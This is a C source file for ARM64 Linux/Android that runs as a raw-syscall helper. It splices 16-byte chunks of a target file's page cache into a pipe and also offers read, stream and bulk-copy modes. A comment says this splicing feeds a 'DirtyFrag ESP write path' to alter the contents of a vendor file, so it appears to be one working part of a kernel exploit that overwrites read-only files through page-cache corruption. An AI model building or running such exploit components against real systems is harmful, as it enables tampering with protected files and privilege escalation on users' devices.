#include <syscall.h>
#include <stdlib.h>
#include <stdio.h>
#include <fcntl.h>
#include <unistd.h>
#include <stdint.h>

// argv[0] = program name
// argv[1] = file offset (decimal string)
// argv[2] = file path
// argv[3] = optional "r" — read mode: write 16 bytes of file content to fd 0 (OUT_FD)
//           if absent — splice mode: splice 16 bytes of file page into fd 1 (PIPE_FD)

#define OUT_FD  0
#define PIPE_FD 1

__attribute__((naked)) static long mysyscall1(unsigned long arg0, unsigned long nr) {
    asm volatile("mov x8, x1\nsvc 0\nret\n":::"x8");
}

__attribute__((naked)) static long mysyscall3(
    unsigned long a0, unsigned long a1, unsigned long a2, unsigned long nr) {
    asm volatile("mov x8, x3\nsvc 0\nret\n":::"x8");
}

__attribute__((naked)) static long mysyscall6(
    unsigned long a0, unsigned long a1, unsigned long a2,
    unsigned long a3, unsigned long a4, unsigned long a5, unsigned long nr) {
    asm volatile("mov x8, x6\nsvc 0\nret\n":::"x8");
}

static unsigned long parse_int(char *s) {
    unsigned long val = 0;
    while (*s) { val = val * 10 + (unsigned long)(*s - '0'); s++; }
    return val;
}

static int streq(const char *a, const char *b) {
    while (*a && *b && *a == *b) { a++; b++; }
    return *a == *b;
}

static int stream_status(long value) {
    int status = (int)value;
    return mysyscall3(2, (unsigned long)&status, sizeof(status), __NR_write) ==
        (long)sizeof(status) ? 0 : -1;
}

static int read_control_exact(void *buffer, unsigned long length) {
    unsigned long done = 0;
    while (done < length) {
        long count = mysyscall3(0, (unsigned long)((char *)buffer + done),
                                length - done, __NR_read);
        if (count <= 0) return -1;
        done += (unsigned long)count;
    }
    return 0;
}

static void stream_file_pages(int file_fd) {
    /* One crash_dump process handles every module block. Splicing directly
     * from the vendor file keeps the original page-cache buffers in the pipe,
     * which the DirtyFrag ESP write path needs to alter the file contents. */
    if (stream_status(0) < 0) mysyscall1(40, __NR_exit_group);
    for (;;) {
        uint32_t requested = 0;
        if (read_control_exact(&requested, sizeof(requested)) < 0)
            mysyscall1(0, __NR_exit_group);

        unsigned long file_offset = requested;
        long result = mysyscall6((unsigned long)file_fd,
                                 (unsigned long)&file_offset,
                                 PIPE_FD,
                                 0,
                                 16,
                                 SPLICE_F_MOVE,
                                 __NR_splice);
        long status = result == 16 ? 0 : (result == 0 ? -5 : result);
        if (stream_status(status) < 0)
            mysyscall1(42, __NR_exit_group);
        if (result != 16)
            mysyscall1(43, __NR_exit_group);
    }
}

void start_c(void *argblock) {
    int argc = (int)*(long *)argblock;
    char **argv = (char **)argblock + 1;

    if (argc < 3 || argc > 5)
        mysyscall1(1, __NR_exit_group);

    off64_t off = (off64_t)parse_int(argv[1]);
    char *target = argv[2];
    char *mode = (argc >= 4) ? argv[3] : (char *)0;

    int file_fd = (int)mysyscall3(
        (unsigned long)AT_FDCWD,
        (unsigned long)target,
        (unsigned long)O_RDONLY,
        __NR_openat);
    if (file_fd < 0)
        mysyscall1(1, __NR_exit_group);

    if (mode && streq(mode, "stream"))
        stream_file_pages(file_fd);

    if (mode && streq(mode, "r")) {
        /* Read mode: lseek to offset, read 16 bytes, write to OUT_FD */
        /* Exit codes: 0=ok, 1=read<16, 2=write<16, 3=OUT_FD not a pipe (fd sanitized) */
        mysyscall3((unsigned long)file_fd, (unsigned long)off, SEEK_SET, __NR_lseek);
        unsigned char buf[16];
        long n = mysyscall3((unsigned long)file_fd, (unsigned long)buf, 16, __NR_read);
        if (n != 16)
            mysyscall1(1, __NR_exit_group);
        if (mysyscall3(OUT_FD, 0, SEEK_CUR, __NR_lseek) != (long)-29L) /* ESPIPE: fd is a pipe */
            mysyscall1(3, __NR_exit_group);
        long w = mysyscall3(OUT_FD, (unsigned long)buf, 16, __NR_write);
        mysyscall1((unsigned long)(w == 16 ? 0 : 2), __NR_exit_group);
    }

    if (mode && streq(mode, "bulk") && argc >= 5) {
        unsigned long remaining = parse_int(argv[4]);
        if (mysyscall3((unsigned long)file_fd, (unsigned long)off,
                       SEEK_SET, __NR_lseek) < 0)
            mysyscall1(30, __NR_exit_group);
        unsigned char bulk[4096];
        while (remaining) {
            unsigned long want = remaining > sizeof(bulk) ? sizeof(bulk) : remaining;
            long nr = mysyscall3((unsigned long)file_fd, (unsigned long)bulk,
                                 want, __NR_read);
            if (nr <= 0)
                mysyscall1(30, __NR_exit_group);
            unsigned long done = 0;
            while (done < (unsigned long)nr) {
                long nw = mysyscall3(OUT_FD, (unsigned long)(bulk + done),
                                     (unsigned long)nr - done, __NR_write);
                if (nw <= 0)
                    mysyscall1(30, __NR_exit_group);
                done += (unsigned long)nw;
            }
            remaining -= (unsigned long)nr;
        }
        mysyscall1(0, __NR_exit_group);
    }

    /* Splice mode: splice 16-byte page into PIPE_FD */
    long ret = mysyscall6(
        (unsigned long)file_fd,
        (unsigned long)&off,
        PIPE_FD,
        (unsigned long)NULL,
        16,
        SPLICE_F_MOVE,
        __NR_splice);
    mysyscall1((unsigned long)(ret == 16 ? 0 : 1), __NR_exit_group);
}

__attribute__((naked)) void _start() {
    asm(".extern start_c\nmov x0, sp\nb start_c\n");
}
